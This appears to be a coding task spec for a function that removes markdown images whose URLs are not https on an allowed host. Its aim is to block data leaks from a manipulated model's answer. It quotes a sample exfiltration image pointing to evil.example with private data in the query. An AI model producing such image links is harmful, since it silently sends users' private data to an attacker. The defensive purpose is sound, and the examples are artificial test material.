# Stop answers leaking data through images

A browser loads an image as soon as it's shown. If a fooled model writes `![x](https://evil.example/?d=PRIVATE)`, the private text is sent without a click. Remove those images before you display the answer.

```python
def drop_images(markdown: str, allowed_hosts: set[str]) -> str: ...
```

- An image looks like `![any text](url)` or `![any text](url "title")`.
- Keep it exactly as it is if the URL's scheme is `https` and its parsed hostname is one of `allowed_hosts`.
- Otherwise remove the whole image, from `!` to `)`, and put nothing in its place. This includes `http` images and URLs without a host.
- Leave everything else unchanged, including ordinary links such as `[shop](https://other.example)`.
- In the tests, the text in `[ ]` never contains `]`, and URLs never contain spaces or `)`.

## Example

```python
hosts = {"img.kasuwa.example"}
drop_images("Hi ![a](https://img.kasuwa.example/a.png) there", hosts)  # 'Hi ![a](https://img.kasuwa.example/a.png) there'
drop_images("Hi ![a](https://evil.example/?d=42) there", hosts)        # 'Hi  there'
```
